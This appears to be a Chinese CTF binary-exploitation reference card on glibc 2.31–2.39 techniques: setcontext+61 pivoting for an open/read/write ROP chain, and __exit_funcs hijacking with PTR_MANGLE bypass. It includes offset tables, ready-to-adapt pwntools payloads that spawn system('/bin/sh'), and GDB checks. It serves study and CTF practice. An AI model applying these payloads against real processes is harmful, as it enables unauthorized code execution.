---
id: glibc-setcontext-orw-and-exit-funcs
title: "setcontext+61 栈迁移 ORW 与 _exit_funcs 的 PTR_MANGLE 绕过"
category: 02-Pwn
subcategory: exit
summary: "用 setcontext+61 按 RDX 切栈执行 ORW，或伪造退出处理器并处理 PTR_MANGLE。"
glibc_versions: [">=2.31", "<=2.39"]
arch: [amd64]
platform: [linux]
primitives: [arbitrary-read, arbitrary-write, libc-leak, tls-leak]
provides: [code-execution, orw-rop, exit-hijack]
mitigations_bypass: [full-relro, ptr-mangle]
reliability: medium
verified_on: []
tags: [glibc-2.35, "setcontext+61", setcontext, ORW, seccomp, _exit_funcs, exit_function_list, PTR_MANGLE, "fs:0x30", pointer-guard, __run_exit_handlers, _IO_switch_to_wget_mode]
sources:
  - "D:/MyMarkdown/CTF-Resources/modern-pwn-docs/code.execution.on.last.libc/README.md"
  - "D:/MyMarkdown/CTF-Resources/modern-pwn-docs/code.execution.on.last.libc/libc.so.6"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/binary-exploitation/arbitrary-write-2-exec/www2exec-atexit.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/binary-exploitation/common-binary-protections-and-bypasses/libc-protections.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

**两条代码执行路线**

| 路线 | 入口 | 控制转移 | 适用场景 |
|---|---|---|---|
| `setcontext+61` | 任意函数指针调用，且 `RDX` 指向可控 mcontext | `RSP=[rdx+0xa0]`、`RIP=[rdx+0xa8]` | seccomp 禁 `execve` 时执行 ORW；House of Cat 的 `_IO_switch_to_wget_mode` 能提供正确 RDX |
| `_exit_funcs` | `exit()`/main return → `__run_exit_handlers` | 解 mangling 后的 `ef_cxa` 函数指针 | 有任意写、能取得/清除 pointer guard、程序正常退出 |

**`setcontext+61` 常见版本约束**

- 在常见 2.31/2.35/2.38 x86_64 构建中，`setcontext` 内部从 `+0x3d`（十进制 61）开始为 `mov rsp, [rdx+0xa0]`，随后加载寄存器并 `push [rdx+0xa8]; ret`。必须先反汇编目标 libc 确认：`objdump -d --start-address=<setcontext> --stop-address=<setcontext+0x90> libc.so.6`。
- **从 +61 进入时跳过** `fldenv [rdx+0xe0]`、`ldmxcsr [rdx+0x1c0]` 以及开头的 `rt_sigprocmask`；因此无需构造 +0xe0 的 FPU 环境，但 `RDX` 必须是有效、可读、至少到 `+0xb0` 的映射。
- 从函数起始地址进入时，`RDI` 才是 ucontext 指针，函数会先做一次 `pop rdx` 再加载；从 `+61` 进入时 `RDX` 决定一切，`RDI` 无关。

**mcontext 字段（x86_64，直接相对传入 `RDX`）**

| 偏移 | 寄存器/字段 | 偏移 | 寄存器/字段 |
|---:|---|---:|---|
| 0x28 | `r8` | 0x30 | `r9` |
| 0x48 | `r12` | 0x50 | `r13` |
| 0x58 | `r14` | 0x60 | `r15` |
| 0x68 | `rdi` | 0x70 | `rsi` |
| 0x78 | `rbp` | 0x80 | `rbx` |
| 0x88 | `rdx` | 0x98 | `rcx` |
| 0xa0 | `rsp` | 0xa8 | `rip` |

**把 `RDX` 指向 frame 的可靠桥：`_IO_switch_to_wget_mode`**

- 该函数先执行 `mov rdx, [wide_data+0x20]`，比较 `[wide_data+0x20] > [wide_data+0x18]`，再经 `wide_data->_wide_vtable->__overflow(fp, WEOF)` 调用。
- 令 `wide_data+0x18=0`、`wide_data+0x20=frame_addr`、`wide_vtable+0x18=setcontext+61`，则调用时 `RDX=frame_addr`。这是 House of Cat 在 2.35 上的标准过渡；在 2.38 的反汇编中同样能看到先从 `0x20(%rax)` 取 `rdx`。
- 若走 House of Apple 2 的 `_IO_wdoallocbuf`，回调参数只保证 `RDI=fp`，不会自动把 `RDX` 设成 `fp`；不要把 `setcontext+61` 直接放进 `wide_vtable+0x68` 而期待 `RDX` 可用。

**`exit_function_list` / `exit_function` 布局（x86_64，`initial` 大小 0x410）**

| 对象 | 偏移 | 字段 |
|---|---:|---|
| `exit_function_list` | 0x00 | `next` |
| `exit_function_list` | 0x08 | `idx`（从后往前消费 `fns[idx-1]`） |
| `exit_function_list` | 0x10 | `fns[0]` |
| `exit_function`（每项 0x20） | 0x00 | `flavor`（`long`；`ef_free=0, ef_us=1, ef_on=2, ef_at=3, ef_cxa=4`） |
| `exit_function` | 0x08 | `func.at` / `func.on.fn` / `func.cxa.fn` |
| `exit_function` | 0x10 | `func.on.arg` / `func.cxa.arg` |
| `exit_function` | 0x18 | `func.cxa.dso_handle` |

- `ef_cxa` 调用形式是 `cxafct(arg, status)`；把 `fn` 设为 mangled `system`、`arg` 设为 `"/bin/sh"` 即 `system("/bin/sh", status)`（第二个参数被 system 忽略）。
- `__exit_funcs` 是 libc 中的一个 **8 字节指针变量**，指向当前 `exit_function_list`；覆盖它比覆盖 `initial` 更直观。`initial` 是局部符号，剥离符号的 libc 需要用精确偏移定位。
- 触发必须是 `exit()` 或 main 正常 return；`_exit()`/`_Exit()` 不执行 `__run_exit_handlers`。
**PTR_MANGLE（x86_64，源码宏）**

- 存放时：`encoded = rol(ptr ^ fs:0x30, 17)`；取出时：`ptr = ror(encoded, 17) ^ fs:0x30`。`fs:0x30` 是 TLS 的 pointer guard，不是栈 canary。
- 例：`ptr=0x7f0012345678`、`guard=0x1122334455667788` → `ptr^guard=0x11224c44475221f0` → `encoded=0x98888ea443e02244`；反向 `ror(0x98888ea443e02244,17)^guard` 还原为 `0x7f0012345678`。
- 取得 guard 的两条路：任意读 `FS_BASE+0x30`；或用已知明文对（常见是 `initial` 中已注册的 mangled `_dl_fini` 与 ld 中真实 `_dl_fini`）算 `guard = ror(enc,17) ^ _dl_fini`。另一条是无读路线：把 `FS_BASE+0x30` 写成 0，再存 `rol(target,17)`。
- 清零 guard 会影响本进程其它已保存的 mangled 指针；放在退出前最后一步，且确认其间没有 setjmp/exit 处理路径使用旧 guard。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

1. **setcontext+61 需要 `RDX` 可控，不是 `RDI`**：用任意写构造一个 0xb0 字节 frame，令 `+0xa0` 为 ROP 栈地址、`+0xa8` 为 `RIP`。若只有 `RDI` 可控，先找 `rdi→rdx` gadget，或改用能加载 `RDX` 的 Cat 路径；直接跳到 +61 只会读一个无关地址。
2. **frame 映射必须连续可读**：至少覆盖 `+0xb0`；若走完整 `setcontext` 入口，还需 `+0xe0` 指向合法 `fldenv` 环境、`+0x1c0` 为合法 MXCSR 值，否则在寄存器加载前就 SIGSEGV。
3. **栈对齐与首跳**：`RIP` 通常先放 `ret` 以对齐/展开栈；`RSP` 指向 ROP 链第一个 gadget 的参数位置。`push [rdx+0xa8]` 后 `ret` 会消耗该栈地址，最终 `RSP` 等于 `[rdx+0xa0]`。用 GDB 检查 `rsp % 16`。
4. **ORW 的 seccomp 约束**：禁用 `execve` 时走 `open/openat → read → write`；若连 `open` 也被禁，查 `openat`/`openat2` 可用性。`system`/one-gadget 在这些题中通常不可取。
5. **退出处理器必须正常到达**：`exit` 先执行 TLS dtors，再执行 `__exit_funcs`（逆序）。伪造列表时 `idx=1`、`flavor=ef_cxa`、`next=NULL`；若 `idx=0` 则不会调用任何项。`__exit_funcs` 指针被改成堆地址时，后续链遍历会把该堆块当 `exit_function_list`。
6. **mangling 必须与最终调用一致**：`__run_exit_handlers` 在调用前执行 `PTR_DEMANGLE`；写入时必须使用 `rol(ptr ^ guard,17)`。若只写 `rol(ptr,17)`，仅在 guard 被覆盖为 0（或本来为 0）时成立；否则 `fn` 变成非法地址。
7. **不要混用 flavor**：`ef_at` 无参数、`ef_on` 的调用形式是 `(status,arg)`、`ef_cxa` 是 `(arg,status)`。要用 `system("/bin/sh")`，用 `ef_cxa`，其 `arg` 放 `"/bin/sh"`；用 `ef_on` 会把 status 放在 `RDI`，通常拿不到 shell。
8. **符号版本敏感**：`initial`、`__exit_funcs`、`__libc_IO_vtables` 和 `setcontext+61` 的运行时地址都是精确 libc/ld 构建的属性；`initial`/`__exit_funcs` 常常是局部符号。任何表四式固定偏移都必须绑定 Build ID/SHA256 并在目标上重取。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

```python
from pwn import flat, p64, SigreturnFrame, ROP

MASK = (1 << 64) - 1
def rol(x, n): return ((x << n) | (x >> (64 - n))) & MASK
def ror(x, n): return ((x >> n) | (x << (64 - n))) & MASK
def mangle(ptr, guard): return rol((ptr ^ guard) & MASK, 17)
def demangle(enc, guard): return ror(enc, 17) ^ guard

# 1) 准备 ORW ROP 与 frame（libc 地址、bss、flag 等均为题目值）
libc.address = LIBC_BASE
bss = HEAP_OR_BSS_WRITABLE
flag_addr = bss + 0x200
pop_rdi = libc.address + POP_RDI_OFF
pop_rsi = libc.address + POP_RSI_OFF
pop_rdx = libc.address + POP_RDX_OFF
ret = libc.address + RET_OFF

rop = flat([
    pop_rdi, flag_addr, pop_rsi, 0, pop_rdx, 0, libc.sym["open"],
    pop_rdi, 3, pop_rsi, bss, pop_rdx, 0x100, libc.sym["read"],
    pop_rdi, 1, pop_rsi, bss, pop_rdx, 0x100, libc.sym["write"],
])

frame_addr = FOUR_WRITABLE_BUFFER
rop_addr = frame_addr + 0x100
frame = SigreturnFrame()
frame.rsp = rop_addr
frame.rip = ret
frame.rdi = 0
frame.rsi = 0
frame.rdx = 0

# 2) 在 House of Cat 的伪结构里把 RDX 设为 frame_addr，调用 +61
wd = flat({0x18: p64(0), 0x20: p64(frame_addr), 0xe0: p64(wv_addr)},
         filler=b"\x00", length=0xe8)
wv = flat({0x18: p64(libc.sym["setcontext"] + 0x3d)},
          filler=b"\x00", length=0xa8)
# write(frame_addr, bytes(frame).ljust(0x100, b"\x00") + rop)
# 其余 fake FILE/vtable 见 House of Cat；exit 路径 vtable=_IO_wfile_jumps+0x30
```

```python
# 3) 经 _exit_funcs 直接调用 system：guard 可来自泄露或清零后的 0
guard = LEAKED_GUARD                         # 或 0（先把 fs:0x30 写成 0）
fn = mangle(libc.sym["system"], guard)
binsh = next(libc.search(b"/bin/sh\x00"))

fake_list = flat({
    0x00: p64(0),                            # next = NULL
    0x08: p64(1),                            # idx = 1
    0x10: p64(4),                            # fns[0].flavor = ef_cxa
    0x18: p64(fn),                           # fns[0].func.cxa.fn
    0x20: p64(binsh),                        # fns[0].func.cxa.arg
}, length=0x40)

write(fake_list_addr, fake_list)
write(libc.sym["__exit_funcs"], p64(fake_list_addr))
# 若只能原地改 initial：flavor 在 libc.sym["initial"]+0x10，
# fn 在 +0x18、arg 在 +0x20（保持原 flavor=ef_cxa、idx>0）
# 最后让程序 exit()/return；不要 _exit()
```
**GDB：确认 setcontext+61 与退出列表**
```gdb
# 1) 反汇编确认偏移；不同 libc 的 +61 可能不是 rsp 指令
set $sc = (char *)&setcontext
x/25i $sc
x/20i $sc+61
# 2) Cat 进入时核对 rdx 与 frame 地址
b _IO_switch_to_wget_mode
c
p/x *(void**)($rdi+0xa0)       # wide_data
p/x *(void**)(*(void**)($rdi+0xa0)+0x20)  # 应为 frame/rdx
si
# 3) 退出时核对 guard 和 flavor
p/x *(unsigned long*)($fs_base+0x30)
x/8gx libc.sym["initial"]
x/8gx libc.sym["__exit_funcs"]
b __run_exit_handlers
```
## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 失败模式 | 症状 | 直接修法 |
|---|---|---|
| 直接把 `setcontext+61` 放到只控制 `RDI` 的 fsop 回调 | SIGSEGV，`RDX` 为 flags/垃圾，取到非法 rsp/rip | 先保证 `RDX=frame`；用 Cat 的 `_IO_switch_to_wget_mode` 把 `wide_data+0x20` 传给 RDX，或找 rdi→rdx gadget |
| setcontext 偏移不准确 | 从 +61 跳到中间指令，寄存器错乱 | 对目标 libc 反汇编找 `mov rsp,QWORD PTR [rdx+0xa0]` 的地址；该偏移只在列出的常见构建中固定 |
| 退出入口是 `_exit` 或列表 `idx=0` | 程序干净退出，无 system 调用 | 换 `exit`/main return；设置 `idx=1`、`flavor=4`；确认覆盖的是 `__exit_funcs` 指针或有效 `initial` 项 |
| pointer guard 没处理 | 跳到乱地址，`__run_exit_handlers` 崩溃 | 用已知 `_dl_fini` 的 mangled 明文反推 guard，或把 TLS+0x30 清零后改用 `rol(target,17)` |
| ORW 链被 seccomp 拦截/栈错位 | 到达 ROP 但返回 -EPERM、卡死或崩溃 | 用 `openat/read/write` 或可用 syscall；GDB 检查 `rsp % 16`、各 `pop` gadget 地址与 ROP 链长度 |
